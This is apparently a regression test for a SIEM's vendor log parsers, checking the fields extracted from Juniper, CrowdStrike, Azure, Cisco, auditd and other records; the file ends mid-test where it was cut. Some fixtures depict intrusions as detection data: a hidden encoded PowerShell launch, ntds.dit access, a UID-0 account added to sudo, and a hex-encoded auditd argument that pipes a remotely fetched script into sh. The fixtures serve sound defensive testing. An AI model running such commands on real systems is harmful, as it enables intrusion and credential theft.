/** ExSIEM — release regression test. */
/**
 * A vendor record is read in the form the vendor actually sends it.
 *
 * WHAT WAS WRONG. Each of these products has a parser, and each parser read a
 * form of the record other than the one the product ships by default:
 *
 *   Juniper SRX     structured-data syslog keeps every value in the SD element
 *                   and leaves MSG empty → stored as a bare syslog line, no
 *                   addresses, no port, no verdict.
 *   Trellix ePO     forwards an XML document; its <EventID> was taken for a
 *                   Windows event id → "Windows Event 1027", threat "EICAR".
 *   Mimecast        SIEM log files are "|"-separated key=value → action "Block|".
 *   Akamai          the SIEM API sends each rule's action base64-encoded and
 *                   the list ";"-joined and URL-encoded → action "ZGVueQ==".
 *   CyberArk        writes ADDRESSES in shost/dhost → no source address, and an
 *                   address filed as the host name.
 *   Cortex XDR      writes users as a list literal (CEF) or a JSON list (API).
 *   CrowdStrike FDR raw sensor events carry no product name and no host name →
 *                   generic JSON, nothing extracted.
 *   Azure Firewall  structured AZFW… categories carry the 5-tuple as properties
 *                   → no addresses, the category name as the action.
 *   Security Hub    arrives through EventBridge wrapped in `detail.findings`.
 *   Cisco IOS       access-list logging writes src(sport) -> dst(dport) → the
 *                   SOURCE port was filed as the port.
 *   Azure activity  carries a display name beside the UPN → "Maria Reyes" as
 *                   the user, which joins with nothing.
 *
 * WHAT THIS PINS. The fields a detection reads from each, on a record in the
 * vendor's own form. tests/fixtures/parser-corpus/coverage_realistic_36.json
 * pins the same records' columns; this file pins what a corpus row cannot —
 * the detail fields, the declined look-alikes, and the multi-value encodings.
 *
 * Run: npx tsx tests/vendor-records-are-read-in-the-form-the-vendor-sends.test.ts
 */
process.env.DATABASE_URL ||= "postgresql://t:t@localhost:5432/t";
process.env.FIELD_ENCRYPTION_KEY ||= "0".repeat(64);
process.env.SESSION_SECRET ||= "test-session-secret-at-least-16-chars";

const { parseLogLine } = await import("../server/logParsers");
const { normalizeParsedLine } = await import("../server/logNormalizer");

let passed = 0, failed = 0;
function ok(cond: unknown, msg: string) { if (cond) { passed++; console.log("  ✓ " + msg); } else { failed++; console.log("  ✗ " + msg); } }
const P = (line: string): any => parseLogLine(line);
const J = (o: unknown): any => parseLogLine(JSON.stringify(o));

// ── Juniper SRX, structured-data syslog ─────────────────────────────────────
const SRX = "<14>1 2024-05-16T10:00:00.123Z srx-edge01 ";
const deny = P(SRX + 'RT_FLOW - RT_FLOW_SESSION_DENY [junos@2636.1.1.1.2.40 source-address="10.20.4.14" source-port="51234" destination-address="198.51.100.77" destination-port="23" service-name="junos-telnet" protocol-id="6" policy-name="deny-all" source-zone-name="trust" destination-zone-name="untrust" application="UNKNOWN" username="N/A" roles="N/A" reason="Denied by policy"]');
ok(deny.parserUsed === "juniper" && deny.sourceIp === "10.20.4.14" && deny.destinationIp === "198.51.100.77" && deny.port === 23,
  `SRX session deny: addresses and destination port  [${deny.parserUsed} ${deny.sourceIp}→${deny.destinationIp}:${deny.port}]`);
ok(/^block/.test(String(deny.action)) && deny.protocol === "tcp" && deny.hostname === "srx-edge01", `…blocked, tcp, from srx-edge01  [${deny.action}/${deny.protocol}/${deny.hostname}]`);
ok(deny.user === undefined, `…and username="N/A" is not a user  [${deny.user}]`);
ok(deny.fields?.policyName === "deny-all" && deny.fields?.sourceZone === "trust" && deny.fields?.destinationZone === "untrust", "…with the policy and both zones");
const idpNone = P(SRX + 'RT_IDS - IDP_ATTACK_LOG_EVENT [junos@2636.1.1.1.2.40 source-address="198.51.100.77" source-port="51234" destination-address="10.20.4.7" destination-port="80" protocol-name="TCP" action="NONE" threat-severity="HIGH" attack-name="HTTP:SQL:INJ:GENERIC" username="N/A"]');
ok(idpNone.category === "ids" && !/^block/.test(String(idpNone.action)) && idpNone.fields?.attackName === "HTTP:SQL:INJ:GENERIC",
  `SRX IDP action="NONE" is an attack that was NOT stopped  [${idpNone.action}]`);
const idpDrop = P(SRX + 'RT_IDS - IDP_ATTACK_LOG_EVENT [junos@2636.1.1.1.2.40 source-address="198.51.100.77" destination-address="10.20.4.7" destination-port="80" protocol-name="TCP" action="DROP" attack-name="HTTP:SQL:INJ:GENERIC"]');
ok(/^block/.test(String(idpDrop.action)), `…and action="DROP" is one that was  [${idpDrop.action}]`);
ok(P('{"program":"RT_FLOW","msg":"RT_FLOW - RT_FLOW_SESSION_DENY [junos@2636.1.1.1.2.40 source-address=\\"10.0.0.1\\"]"}')?.parserUsed !== "juniper",
  "a JSON document that quotes an SRX line is not an SRX line");

// ── Trellix / McAfee ePO, XML over syslog ───────────────────────────────────
const epo = P('<29>1 2024-05-16T10:00:03.0Z EPO01 EPOEvents - EventFwd [agentInfo@3401 tenantId="1" bpsId="1" tenantGUID="{00000000-0000-0000-0000-000000000000}" tenantNodePath="1\\2"] <?xml version="1.0" encoding="UTF-8"?><EPOEvent><MachineInfo><MachineName>FIN-WS-014</MachineName><IPAddress>10.20.4.14</IPAddress><UserName>SYSTEM</UserName></MachineInfo><SoftwareInfo ProductName="McAfee Endpoint Security" ProductVersion="10.7.0.1285" ProductFamily="TVD"><Event><EventID>1027</EventID><Severity>2</Severity><GMTTime>2024-05-16T09:59:58</GMTTime><CommonFields><ThreatName>EICAR test file</ThreatName><ThreatType>test</ThreatType><ThreatActionTaken>IDS_ALERT_ACT_TAK_DEL</ThreatActionTaken><TargetUserName>CORP\\mreyes</TargetUserName><TargetFileName>C:\\Users\\mreyes\\Downloads\\eicar.com</TargetFileName></CommonFields></Event></SoftwareInfo></EPOEvent>');
ok(/^mcafee/.test(String(epo.parserUsed)), `ePO XML is an ePO event, not a Windows one  [${epo.parserUsed}]`);
ok(/EICAR test file/.test(String(epo.message)), `…the threat name is whole  [${String(epo.message).slice(0, 40)}]`);
ok(epo.hostname === "FIN-WS-014" && epo.sourceIp === "10.20.4.14", `…on the machine that reported it  [${epo.hostname}/${epo.sourceIp}]`);
ok(epo.user === "mreyes" || epo.user === "CORP\\mreyes", `…the person, not the agent's SYSTEM account  [${epo.user}]`);
ok(epo.action === "deleted" && epo.timestamp instanceof Date && epo.timestamp.toISOString() === "2024-05-16T09:59:58.000Z", `…deleted, at the event's own GMT time  [${epo.action}]`);

// ── Mimecast SIEM log file ──────────────────────────────────────────────────
const mc = P("datetime=2024-05-16T14:06:40+0100|aCode=015vTYvNN-Wn30v7M5MzNw|acc=C0A0|reason=malicious|url=https://login-corp.example-secure.top/owa|route=inbound|sourceIp=203.0.113.77|sender=billing@supplier-payments.example|recipient=mreyes@corp.example|urlCategory=Phishing & Fraud|action=Block|subject=Overdue invoice 44812");
ok(mc.parserUsed === "mimecast" && /^block/.test(String(mc.action)), `Mimecast pipe record: blocked  [${mc.parserUsed}/${mc.action}]`);
ok(mc.sourceIp === "203.0.113.77" && mc.fields?.url === "https://login-corp.example-secure.top/owa" && mc.fields?.targetUser === "mreyes@corp.example",
  "…with the sending address, the link and the recipient");
ok(mc.timestamp.toISOString() === "2024-05-16T13:06:40.000Z", `…and "+0100" is an offset  [${mc.timestamp.toISOString()}]`);

// ── Akamai SIEM API ─────────────────────────────────────────────────────────
const ak = (ruleActions: string) => J({ attackData: { clientIP: "198.51.100.77", configId: "14227", policyId: "qik1_26545", ruleActions, ruleMessages: "TG9jYWwgRmlsZSBJbmNsdXNpb24gKExGSSk=", rules: "OTUwMjAz" },
  httpMessage: { host: "shop.corp.example", method: "GET", path: "/download", port: "443", start: "1715853600", status: "403" }, type: "akamai_siem", format: "json", version: "1.0" });
ok(/^(block|deny)/.test(String(ak("ZGVueQ==").action)), `Akamai base64 "deny" is a deny  [${ak("ZGVueQ==").action}]`);
ok(/^(block|deny)/.test(String(ak("YWxlcnQ%3d%3bZGVueQ%3d%3d").action)), `…and so is alert;deny, URL-encoded with each part padded  [${ak("YWxlcnQ%3d%3bZGVueQ%3d%3d").action}]`);
ok(!/^(block|deny)/.test(String(ak("YWxlcnQ=").action)), `…while a lone alert is not  [${ak("YWxlcnQ=").action}]`);

// ── CEF: what three products mean by its fields ─────────────────────────────
const ca = P('CEF:0|Cyber-Ark|Vault|12.2.0000|295|Retrieve password|5|act=Retrieve password suser=mreyes fname=Root\\Operating System-UnixSSH-10.20.4.7-root dvc=10.20.0.3 shost=10.20.4.14 dhost=10.20.4.7 duser=root cs2Label="Safe Name" cs2=Linux-Root msg=Emergency change');
ok(ca.sourceIp === "10.20.4.14" && ca.destinationIp === "10.20.4.7", `CyberArk: an address in shost/dhost is the source/destination address  [${ca.sourceIp}→${ca.destinationIp}]`);
ok(ca.hostname !== "10.20.4.14" && ca.category === "privileged_access" && ca.fields?.targetUser === "root", `…not the host name; privileged access to root  [${ca.hostname}/${ca.category}]`);
const caFail = P('CEF:0|Cyber-Ark|Vault|12.2.0000|4|Logon Failure|7|act=Logon Failure suser=svc-backup shost=198.51.100.77 msg=Failure: PVWA Authentication failure for User svc-backup from station 198.51.100.77');
ok(caFail.action === "login_failed" && caFail.category === "authentication" && caFail.sourceIp === "198.51.100.77", `CyberArk logon failure is a failed login from its station  [${caFail.action}]`);
const cx = P("CEF:0|Palo Alto Networks|Cortex XDR|Cortex XDR 3.9|XDR Agent|WildFire Malware|8|end=1715853600000 shost=FIN-WS-014 cat=Malware msg=Suspicious executable detected suser=['CORP\\\\mreyes'] act=Prevented (Blocked)");
ok(cx.user === "mreyes" || cx.user === "CORP\\mreyes", `Cortex XDR CEF: a list-literal user is the name inside it  [${cx.user}]`);
const zs = P("CEF:0|Zscaler|NSSWeblog|5.7|Blocked|Not allowed to browse this category|7|act=Blocked app=HTTPS dhost=paste-drop.example.net dst=198.51.100.77 src=10.20.4.14 request=paste-drop.example.net/upload suser=mreyes@corp.example devicehostname=FIN-WS-014");
ok(zs.hostname === "FIN-WS-014" && zs.fields?.destinationHost === "paste-drop.example.net" && zs.category === "proxy", `Zscaler: the web site is the destination, not the host  [${zs.hostname}]`);
const cefHost = P("CEF:0|Acme|Widget|1.0|100|Something happened|3|shost=ws-22 src=10.1.1.1 dhost=srv-9 dst=10.1.1.2");
ok(cefHost.hostname === "ws-22" && cefHost.sourceIp === "10.1.1.1", `…and an ordinary shost is still the host name  [${cefHost.hostname}]`);

// ── Cortex XDR alerts API ───────────────────────────────────────────────────
const cxj = J({ alert_id: "48213", detection_timestamp: 1715853600000, name: "WildFire Malware", category: "Malware", host_ip: ["10.20.4.14"], host_name: "FIN-WS-014", action: "BLOCKED", severity: "high", user_name: ["CORP\\mreyes"], actor_process_image_name: "explorer.exe" });
ok(cxj.user === "mreyes" || cxj.user === "CORP\\mreyes", `Cortex XDR JSON: user_name as a list  [${cxj.user}]`);

// ── CrowdStrike Falcon Data Replicator ──────────────────────────────────────
const FDR = { aid: "0a1b2c3d4e5f60718293a4b5c6d7e8f9", aip: "203.0.113.9", cid: "f0e1d2c3b4a5968778695a4b3c2d1e0f", event_platform: "Win" };
const proc = J({ ...FDR, event_simpleName: "ProcessRollup2", name: "ProcessRollup2V19", timestamp: "1715853600123", CommandLine: "powershell.exe -nop -w hidden -enc SQBFAFgA", ImageFileName: "\\Device\\HarddiskVolume3\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", ParentBaseFileName: "winword.exe", UserName: "mreyes", SHA256HashData: "de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c" });
ok(proc.parserUsed === "crowdstrike-fdr" && proc.category === "process", `FDR ProcessRollup2 is a process event  [${proc.parserUsed}/${proc.category}]`);
ok(proc.fields?.processName === "powershell.exe" && proc.fields?.parentProcessName === "winword.exe" && /-enc SQBFAFgA/.test(String(proc.fields?.commandLine)), "…with the process, its parent and the command line");
ok(proc.sourceIp === undefined && proc.fields?.agentId === FDR.aid, `…and the site's public address is not the host's  [${proc.sourceIp}]`);
const out = J({ ...FDR, event_simpleName: "NetworkConnectIP4", name: "NetworkConnectIP4V5", timestamp: "1715853601456", LocalAddressIP4: "10.20.4.14", LocalPort: "51400", RemoteAddressIP4: "198.51.100.77", RemotePort: "443", Protocol: "6", ConnectionDirection: "0" });
ok(out.sourceIp === "10.20.4.14" && out.destinationIp === "198.51.100.77" && out.port === 443 && out.protocol === "tcp", `FDR outbound connection  [${out.sourceIp}→${out.destinationIp}:${out.port}]`);
const inb = J({ ...FDR, event_simpleName: "NetworkReceiveAcceptIP4", name: "NetworkReceiveAcceptIP4V5", timestamp: "1715853601456", LocalAddressIP4: "10.20.4.14", LocalPort: "3389", RemoteAddressIP4: "198.51.100.77", RemotePort: "51400", Protocol: "6", ConnectionDirection: "1" });
ok(inb.sourceIp === "198.51.100.77" && inb.destinationIp === "10.20.4.14" && inb.port === 3389, `FDR accepted connection: the remote end is the source  [${inb.sourceIp}→${inb.destinationIp}:${inb.port}]`);
const logon = J({ ...FDR, event_simpleName: "UserLogon", name: "UserLogonV9", timestamp: "1715853500000", UserName: "mreyes", LogonType: "10", LogonDomain: "CORP", RemoteAddressIP4: "198.51.100.77" });
ok(logon.action === "login" && logon.category === "authentication" && logon.sourceIp === "198.51.100.77" && logon.fields?.logonType === "10", `FDR UserLogon over RDP  [${logon.action}/${logon.sourceIp}]`);
const det = J({ event_simpleName: "DetectionSummaryEvent", DetectName: "Credential Theft", Severity: 5, ComputerName: "FIN-WS-014", UserName: "jdoe", FileName: "procdump64.exe", PatternDispositionDescription: "Prevention, process blocked.", aid: "9f2c11ee", cid: "7c1de4a0" });
ok(det.parserUsed !== "crowdstrike-fdr", `a detection summary is not a raw sensor event  [${det.parserUsed}]`);

// ── Azure Firewall, structured logs ─────────────────────────────────────────
const RID = "/SUBSCRIPTIONS/11111111-2222-3333-4444-555555555555/RESOURCEGROUPS/NET/PROVIDERS/MICROSOFT.NETWORK/AZUREFIREWALLS/AZFW-HUB";
const fw = J({ time: "2024-05-16T10:00:00.1234567Z", resourceId: RID, category: "AZFWNetworkRule", operationName: "AZFWNetworkRule", properties: { Protocol: "TCP", SourceIp: "10.20.4.14", SourcePort: 51234, DestinationIp: "198.51.100.77", DestinationPort: 6667, Action: "Deny", Rule: "deny-irc-out" } });
ok(fw.sourceIp === "10.20.4.14" && fw.destinationIp === "198.51.100.77" && fw.port === 6667 && /^block/.test(String(fw.action)), `AZFWNetworkRule deny  [${fw.sourceIp}→${fw.destinationIp}:${fw.port} ${fw.action}]`);
const app = J({ time: "2024-05-16T10:00:00.1234567Z", resourceId: RID, category: "AZFWApplicationRule", properties: { Protocol: "Https", SourceIp: "10.20.4.14", SourcePort: 51300, DestinationPort: 443, Fqdn: "cdn-telemetry.example.top", TargetUrl: "", Action: "Allow", Rule: "allow-web" } });
ok(/^allow/.test(String(app.action)) && app.fields?.fqdn === "cdn-telemetry.example.top" && app.hostname === "AZFW-HUB", `AZFWApplicationRule allow names the FQDN  [${app.action}]`);

// ── Security Hub through EventBridge ────────────────────────────────────────
const sh = J({ version: "0", "detail-type": "Security Hub Findings - Imported", source: "aws.securityhub", account: "123456789012", time: "2024-05-16T10:00:05Z", region: "us-east-1",
  detail: { findings: [{ SchemaVersion: "2018-10-08", Id: "arn:aws:securityhub:us-east-1:123456789012:finding/a1", AwsAccountId: "123456789012", CreatedAt: "2024-05-16T10:00:00.000Z", Severity: { Label: "HIGH" }, Title: "S3.8 S3 general purpose buckets should block public access", Description: "Checks bucket-level public access block.", Resources: [{ Type: "AwsS3Bucket", Id: "arn:aws:s3:::corp-finance-exports" }] }] } });
ok(sh.parserUsed === "aws-security-hub" && /S3\.8/.test(String(sh.message)) && sh.level === "error", `Security Hub finding inside an EventBridge event  [${sh.parserUsed}/${sh.level}]`);

// ── Cisco IOS ───────────────────────────────────────────────────────────────
const acl = P("<190>1251: May 16 10:06:00.001 UTC: %SEC-6-IPACCESSLOGP: list OUTSIDE-IN denied tcp 198.51.100.77(51234) -> 10.20.4.7(23), 1 packet");
ok(acl.port === 23 && acl.category === "firewall" && acl.sourceIp === "198.51.100.77" && acl.destinationIp === "10.20.4.7", `IOS access-list hit: the DESTINATION port, and it is packet filtering  [${acl.port}/${acl.category}]`);
const cfg = P("<189>1240: rtr-core01: May 16 10:05:00.501 UTC: %SYS-5-CONFIG_I: Configured from console by netops on vty0 (10.20.4.14)");
ok(cfg.action === "config_change" && cfg.user === "netops" && cfg.sourceIp === "10.20.4.14", `IOS CONFIG_I is a configuration change by netops  [${cfg.action}/${cfg.user}]`);
ok(cfg.timestamp.getUTCMonth() === 4 && cfg.timestamp.getUTCDate() === 16 && cfg.timestamp.getUTCHours() === 10, `…at the time the router stamped  [${cfg.timestamp.toISOString()}]`);

// ── Azure activity log ──────────────────────────────────────────────────────
const act = J({ time: "2024-05-16T10:00:00.1234567Z", resourceId: "/SUBSCRIPTIONS/11111111-2222-3333-4444-555555555555/PROVIDERS/MICROSOFT.AUTHORIZATION/ROLEASSIGNMENTS/A1B2C3D4-0000-1111-2222-333344445555", operationName: "MICROSOFT.AUTHORIZATION/ROLEASSIGNMENTS/WRITE", category: "Administrative", resultType: "Success", callerIpAddress: "198.51.100.77",
  identity: { claims: { "http://schemas.xmlsoap.org/ws/2005/05/identity/claims/upn": "mreyes@corp.example", name: "Maria Reyes" } }, level: "Information", properties: { statusCode: "Created" } });
ok(act.user === "mreyes@corp.example", `Azure activity: the UPN, not the display name  [${act.user}]`);

// ── Sysmon event 3 and Linux account changes ────────────────────────────────
const sm3 = J({ "@timestamp": "2024-05-16T10:00:00.123Z", agent: { type: "winlogbeat" }, host: { name: "FIN-WS-014" }, winlog: { channel: "Microsoft-Windows-Sysmon/Operational", provider_name: "Microsoft-Windows-Sysmon", event_id: "3", computer_name: "FIN-WS-014",
  event_data: { Image: "C:\\Windows\\System32\\rundll32.exe", User: "CORP\\mreyes", Protocol: "tcp", SourceIp: "10.20.4.14", SourcePort: "51400", DestinationIp: "198.51.100.77", DestinationPort: "443" } }, event: { code: "3" } });
ok(sm3.sourceIp === "10.20.4.14" && sm3.destinationIp === "198.51.100.77" && sm3.port === 443 && sm3.protocol === "tcp", `Sysmon 3 states both ends and the port  [${sm3.sourceIp}→${sm3.destinationIp}:${sm3.port}]`);
const ua = P("<86>May 16 10:00:20 web-01 useradd[4420]: new user: name=svc-update, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/0");
ok(ua.user === "svc-update" && ua.action === "user_created" && ua.category === "account_management" && ua.level === "warn", `useradd: the account created, and UID 0 is not routine  [${ua.user}/${ua.action}/${ua.level}]`);
const um = P("<86>May 16 10:00:30 web-01 usermod[4430]: add 'svc-update' to group 'sudo'");
ok(um.user === "svc-update" && um.action === "group_member_added" && um.fields?.group === "sudo" && um.level === "warn", `usermod: added to sudo  [${um.user}/${um.action}]`);
const umPlain = P("<86>May 16 10:00:31 web-01 usermod[4431]: add 'svc-update' to group 'video'");
ok(umPlain.level === "info", `…while an ordinary group is routine  [${umPlain.level}]`);

// ── Products whose reader was written for a format the product does not emit ──
const syn = P("<12>May 16 10:00:00 nas01 Connection: User [admin] from [198.51.100.77] failed to log in via [DSM] due to authorization failure.");
ok(syn.parserUsed === "synology" && syn.action === "login_failed" && syn.user === "admin" && syn.sourceIp === "198.51.100.77" && syn.hostname === "nas01", `Synology DSM failed login  [${syn.parserUsed}/${syn.action}/${syn.user}]`);
const synDel = P("<14>May 16 10:00:10 nas01 WinFileService Event: delete, Path: /finance/q1/ledger.xlsx, File/Folder: File, Size: 1.21 MB, User: mreyes, IP: 10.20.4.14");
ok(synDel.action === "delete" && synDel.fields?.filePath === "/finance/q1/ledger.xlsx" && synDel.user === "mreyes", `Synology file deleted over SMB  [${synDel.action}]`);
const NPS = (type: string, reason: string) => `"NPS01","IAS",05/16/2024,10:00:02,${type},"CORP\\mreyes","corp.example/Users/Maria Reyes","00-11-22-33-44-55","AA-BB-CC-DD-EE-FF",,,"wlc-hq","10.20.0.2",13,0,"10.20.0.2","wlc-hq",,,19,,,2,11,"Wireless",${reason},"311 1 10.20.0.10",,,,`;
const npsRej = P(NPS("3", "16")), npsAcc = P(NPS("2", "0")), npsReq = P(NPS("1", "0"));
ok(npsRej.action === "login_failed" && npsRej.level === "warn" && npsRej.fields?.reasonCode === "16" && npsRej.hostname === "NPS01", `NPS Access-Reject is a failed login with its reason code  [${npsRej.action}/${npsRej.fields?.reasonCode}]`);
ok(npsAcc.action === "login" && npsReq.action === undefined, `…an accept is a login and a request is neither  [${npsAcc.action}/${npsReq.action}]`);
ok(npsRej.timestamp.toISOString() === "2024-05-16T10:00:02.000Z", `…at the time the record states  [${npsRej.timestamp.toISOString()}]`);
const tc = P('[2024-05-16 10:00:00,123]   INFO - tbrains.buildServer.ACTIVITIES.AUDIT - user_create: User "svc-update" was created by "user with id=12"');
ok(tc.parserUsed === "teamcity" && tc.action === "user_create" && tc.category === "audit" && tc.fields?.actorId === "12", `TeamCity audit trail  [${tc.parserUsed}/${tc.action}]`);
const jp = J({ caid: "a1", certid: "c3", input: { eventType: "GPThreatMatchExecEvent", host: { hostname: "MRS-MBP", ips: ["10.20.4.21"], serial: "C02XK1ABJG5J" },
  match: { actions: [{ name: "Report" }], event: { timestamp: 1715853600.123, path: "/Users/mreyes/Downloads/Installer.app/Contents/MacOS/Installer", user: "mreyes" }, facts: [{ actions: [{ name: "Prevented" }], human: "Adware.OSX.Pirrit", severity: 2 }], severity: 2 } } });
ok(jp.parserUsed === "jamf" && jp.hostname === "MRS-MBP" && jp.user === "mreyes" && /^block/.test(String(jp.action)) && jp.fields?.threatName === "Adware.OSX.Pirrit", `Jamf Protect alert  [${jp.parserUsed}/${jp.action}]`);
const ecs = J({ "@timestamp": "2024-05-16T10:00:00.123Z", agent: { type: "endpoint" }, event: { kind: "alert", module: "endpoint", category: ["malware", "intrusion_detection", "file"], type: ["info", "denied"], action: "creation" }, message: "Malware Prevention Alert", host: { name: "FIN-WS-014" }, user: { name: "mreyes" } });
ok(ecs.category === "malware" && /^(block|den)/.test(String(ecs.action)), `ECS lists: the first category, and ["info","denied"] is a denial  [${ecs.category}/${ecs.action}]`);
const mg = J({ t: { $date: "2024-05-16T10:00:00.123+00:00" }, s: "I", c: "ACCESS", id: 20249, ctx: "conn118", msg: "Authentication failed", attr: { mechanism: "SCRAM-SHA-256", principalName: "admin", authenticationDatabase: "admin", remote: "198.51.100.77:51234", error: "AuthenticationFailed" } });
ok(mg.port === undefined && mg.sourceIp === "198.51.100.77", `MongoDB: the client's ephemeral port is not the destination port  [${mg.port}]`);

const cfg2 = J({ version: "0", "detail-type": "Config Rules Compliance Change", source: "aws.config", account: "111122223333", time: "2026-07-02T10:00:00Z", region: "us-east-1",
  detail: { resourceId: "corp-finance-exports", awsRegion: "us-east-1", configRuleName: "s3-bucket-public-read-prohibited", resourceType: "AWS::S3::Bucket",
    newEvaluationResult: { complianceType: "NON_COMPLIANT", resultRecordedTime: "2026-07-02T10:00:00.000Z" }, oldEvaluationResult: { complianceType: "COMPLIANT" } } });
ok(cfg2.parserUsed === "aws-config" && /NON_COMPLIANT/.test(String(cfg2.message)) && /corp-finance-exports/.test(String(cfg2.message)) && cfg2.level === "warn",
  `AWS Config compliance change inside an EventBridge event  [${cfg2.parserUsed}/${cfg2.level}]`);

// ── Windows events through a JSON shipper keep their EventData ───────────────
const W = (code: string, ed: Record<string, string>) => J({ "@timestamp": "2026-07-02T10:00:00.123Z", agent: { type: "winlogbeat" }, host: { name: "DC01" },
  winlog: { channel: "Security", provider_name: "Microsoft-Windows-Security-Auditing", event_id: code, computer_name: "DC01", event_data: ed }, event: { code } });
const w5145 = W("5145", { SubjectUserName: "mreyes", SubjectDomainName: "CORP", IpAddress: "10.20.4.14", ShareName: "\\\\*\\IPC$", RelativeTargetName: "winreg", AccessMask: "0x12019f" });
ok(/share=\S*IPC\$ relativeTarget=winreg/.test(String(w5145.message)) && w5145.fields?.relativeTarget === "winreg", `Winlogbeat 5145 names the share and the pipe  [${String(w5145.message).slice(-60)}]`);
const w4663 = W("4663", { SubjectUserName: "mreyes", ObjectName: "C:\\Windows\\NTDS\\ntds.dit", ProcessName: "C:\\Windows\\System32\\esentutl.exe" });
ok(/ntds\.dit/.test(String(w4663.message)) && /esentutl\.exe/.test(String(w4663.message)), "…and 4663 still names the object and the process");

// ── Infrastructure and identity products ─────────────────────────────────────
const tp = J({ code: "T1000W", event: "user.login", success: false, error: "invalid username, password or second factor", method: "local", user: "mreyes", "addr.remote": "198.51.100.77:51234", time: "2024-05-16T10:00:18.123Z", uid: "a1" });
ok(tp.action === "login_failed" && tp.level === "warn", `Teleport success:false is a failed login whatever the error text says  [${tp.action}]`);
const sw = P("<30>May 16 10:00:05 vpn02 charon[4412]: 12[IKE] received AUTHENTICATION_FAILED notify error");
const swOk = P("<30>May 16 10:00:30 vpn02 charon[4412]: 09[IKE] IKE_SA rw-eap[12] established between 203.0.113.9[vpn.corp.example]...198.51.100.77[mreyes]");
const swSite = P("<30>May 16 10:00:31 vpn02 charon[4412]: 09[IKE] IKE_SA s2s[13] established between 203.0.113.9[203.0.113.9]...198.51.100.77[branch.corp.example]");
ok(sw.parserUsed === "strongswan" && sw.action === "login_failed" && sw.hostname === "vpn02", `strongSwan authentication failure through syslog  [${sw.parserUsed}/${sw.action}]`);
ok(swOk.action === "login" && swOk.user === "mreyes" && swOk.sourceIp === "198.51.100.77" && swSite.user === undefined, `…a road-warrior is a user, a site-to-site peer is not  [${swOk.user}/${swSite.user}]`);
const mt = P("<28>May 16 10:00:08 rtr-branch system,error,critical login failure for user admin from 198.51.100.77 via ssh");
ok(mt.parserUsed === "mikrotik" && mt.action === "login_failed" && mt.user === "admin" && mt.hostname === "rtr-branch" && mt.fields?.service === "ssh", `RouterOS login failure  [${mt.parserUsed}/${mt.action}]`);
const pf = P("<22>May 16 10:00:00 mx01 postfix/smtpd[4412]: warning: unknown[198.51.100.77]: SASL LOGIN authentication failed: UGFzc3dvcmQ6");
ok(pf.action === "login_failed" && pf.category === "authentication" && pf.level === "warn", `Postfix SASL failure is a failed login  [${pf.action}/${pf.level}]`);
const dv = P("<22>May 16 10:00:02 mx01 dovecot: imap-login: Disconnected (auth failed, 3 attempts in 12 secs): user=<mreyes>, method=PLAIN, rip=198.51.100.77, lip=10.20.4.9, TLS");
ok(dv.action === "login_failed" && dv.user === "mreyes", `Dovecot "auth failed" disconnect is a failed login  [${dv.action}]`);
const hp = P('<134>May 16 10:00:00 lb01 haproxy[4412]: 198.51.100.77:51234 [16/May/2024:10:00:00.123] fe_https~ be_shop/web-01 0/0/1/4/5 403 211 - - ---- 12/12/0/0/0 0/0 "GET /x HTTP/1.1"');
ok(hp.port === undefined && hp.fields?.sourcePort === "51234", `HAProxy: the client's ephemeral port is not the destination port  [${hp.port}]`);
const kp = J({ kind: "Event", apiVersion: "audit.k8s.io/v1", level: "RequestResponse", auditID: "c0c1", stage: "ResponseComplete", requestURI: "/api/v1/namespaces/production/pods", verb: "create", user: { username: "mreyes" }, sourceIPs: ["198.51.100.77"],
  objectRef: { resource: "pods", namespace: "production", name: "debug" }, responseStatus: { code: 201 }, requestObject: { spec: { hostPID: true, containers: [{ name: "debug", securityContext: { privileged: true } }] } }, requestReceivedTimestamp: "2026-07-02T10:00:00.120000Z" });
ok(/privileged=true/.test(String(kp.message)) && /hostPID=true/.test(String(kp.message)) && kp.level === "warn", `Kubernetes pod create carries its security flags  [${String(kp.message).slice(-50)}]`);

// ── …and the gate keeps them ────────────────────────────────────────────────
// A record that gains its own category must not lose its place in storage: the
// gate scores by category, and an info-level record in a category it does not
// count as security is dropped as noise. That is how an account created on a
// Linux server stopped being stored the moment it stopped being "authentication".
const { gateLog } = await import("../server/logGate");
const kept = async (line: string, why: string) => {
  const g: any = await gateLog(line, "probe-host", "info", "syslog");
  ok(g.action === "store", `the gate stores ${why}  [${g.action}: ${g.reason}]`);
};
await kept("<34>1 2026-07-02T10:00:00.000Z web-01 useradd 4242 - - new user: name=svc-report, UID=1107, GID=1107, home=/home/svc-report, shell=/bin/bash", "a Linux account creation");
await kept("<34>1 2026-07-02T10:00:00.000Z web-01 usermod 4243 - - add 'svc-report' to group 'video'", "a Linux group change");
await kept("CEF:0|Thycotic Software|Secret Server|11.5.000002|10004|SECRET - VIEW|2|msg=[[SecretServer]] Event: [Secret] Action: [View] By User: mreyes Item name: prod-db-root suser=mreyes src=10.20.4.14 fname=prod-db-root cs3Label=Folder cs3=Linux", "a secret viewed in Secret Server");
await kept("CEF:0|Cyber-Ark|Vault|12.2.0000|295|Retrieve password|3|act=Retrieve password suser=mreyes shost=10.20.4.14 dhost=10.20.4.7 duser=root cs2Label=\"Safe Name\" cs2=Linux-Root", "a password retrieved from the CyberArk vault");
await kept("CEF:0|Incapsula|SIEMintegration|1|1|Illegal Resource Access|3| sourceServiceName=shop.corp.example src=198.51.100.77 request=shop.corp.example/download requestMethod=GET app=HTTPS act=REQ_BLOCKED_SECURITY", "a request Imperva blocked");

// ── A key the parser lifted is not stored a second time as a label ──────────
const dupLine = "CEF:0|Trend Micro|Deep Security Agent|20.0.0.877|4000000|Eicar_test_file|6|dvchost=fin-ws-014 filePath=C:\\\\Users\\\\mreyes\\\\Desktop\\\\eicar.exe act=Delete msg=Realtime";
const dupP = P(dupLine);
const dupN: any = normalizeParsedLine(dupP, undefined, dupLine);
ok(dupP.fields?.filePath && dupN?.labels?.filePath === undefined, `a CEF filePath is in its column and not also a label  [${dupN?.labels?.filePath}]`);

// ── A command line auditd wrote in hex is readable by the rules ─────────────
// auditd hex-encodes any argument holding a space or a quote. The decoded
// command reached a field, but rules read the message, and the message kept the
// hex — so `bash -c "<anything>"` matched no command-line rule at all.
{
  const hexLine = 'type=EXECVE msg=audit(1782990000.123:4422): argc=3 a0="bash" a1="-c" a2=6375726C202D7320687474703A2F2F3139382E35312E3130302E37372F782E7368207C207368';
  const hp = P(hexLine);
